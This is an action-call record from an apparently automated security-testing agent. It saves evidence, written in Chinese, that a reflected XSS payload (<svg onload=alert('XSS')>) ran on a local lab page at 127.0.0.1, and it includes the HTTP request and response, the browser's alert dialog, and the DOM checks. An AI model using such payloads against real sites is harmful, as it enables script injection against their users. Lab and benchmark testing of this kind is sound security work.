# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","command":"do_http_request GET 'http://127.0.0.1:33087/page?name=%3Csvg%20onload%3Dalert(%27XSS%27)%3E' ; use_browser open same URL","evidence_content":"payload_execution — 目标 http://127.0.0.1:33087/page，payload name=\u003csvg onload=alert('XSS')\u003e（URL 编码 %3Csvg%20onload%3Dalert(%27XSS%27)%3E）。\n一手 HTTP 证据（do_http_request）：请求 GET /page?name=%3Csvg+onload%3Dalert%28%27XSS%27%29%3E HTTP/1.1，响应 HTTP/1.0 200 OK、Content-Length 941，正文在 \u003cinput type=text name=name\u003e 之后原样输出 \"\u003csvg onload=alert('XSS')\u003e\"，未被转义或过滤。\n浏览器执行证据（use_browser，session=xss33087，headless）：op=open 该 URL 后页面 JS 立即调用 alert 并阻塞导航，返回 dialog_type=alert、dialog_message=\"XSS\"，错误信息 \"blocked by javascript dialog (type=alert message=\\\"XSS\\\")\"；随后 op=handle_dialog action=accept 返回 \"handling dialog: type=alert message=XSS action=accept\"、\"dialog handled: accepted\"。\nDOM 证据（op=eval）：body.innerHTML 含 \"\u003csvg onload=\\\"alert('XSS')\\\"\u003e\"（浏览器解析为 SVG 元素），location.href 为该 payload URL，document.cookie 为空。\n控制含义：反射型 XSS 已在真实浏览器中执行含大写 XSS 的脚本（alert('XSS')），xss_executed=true，无需用户交互。","evidence_id":"payload_execution","identifier":"p3_payload_execution_evidence","tool_call_id":"call_b703a0c539d04c81803cf9e8","tool_name":"do_http_request"}
```

